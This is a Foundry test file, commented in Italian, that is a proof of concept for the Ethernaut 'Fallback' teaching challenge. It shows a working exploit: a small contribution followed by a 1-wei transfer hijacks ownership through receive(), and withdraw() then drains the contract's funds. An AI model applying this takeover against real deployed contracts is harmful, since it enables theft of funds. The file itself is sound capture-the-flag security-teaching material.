// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// PoC di riferimento: Ethernaut Fallback — ownership takeover via receive() + drain.
// Esegui: forge test --match-path "examples/poc/FallbackTakeover_PoC.t.sol" -vvv

import "forge-std/Test.sol";
import {Fallback} from "../vulnerable/Fallback.sol";

contract FallbackTakeoverPoC is Test {
    Fallback target;
    address deployer = makeAddr("deployer");
    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.prank(deployer);
        target = new Fallback();          // owner = deployer
        vm.deal(address(target), 5 ether); // fondi da drenare
    }

    function test_exploit() public {
        vm.deal(attacker, 1 ether);
        uint256 before = attacker.balance;

        vm.startPrank(attacker);
        target.contribute{value: 0.0005 ether}();              // contributions[attacker] > 0
        (bool ok, ) = address(target).call{value: 1 wei}("");  // triggera receive() -> owner = attacker
        require(ok, "send failed");
        assertEq(target.owner(), attacker, "takeover fallito");
        target.withdraw();                                      // onlyOwner: ora è l'attaccante
        vm.stopPrank();

        // INVARIANTE DI PROFITTO
        assertGt(attacker.balance, before, "nessun profitto");
        assertEq(address(target).balance, 0, "contratto non drenato");
    }
}
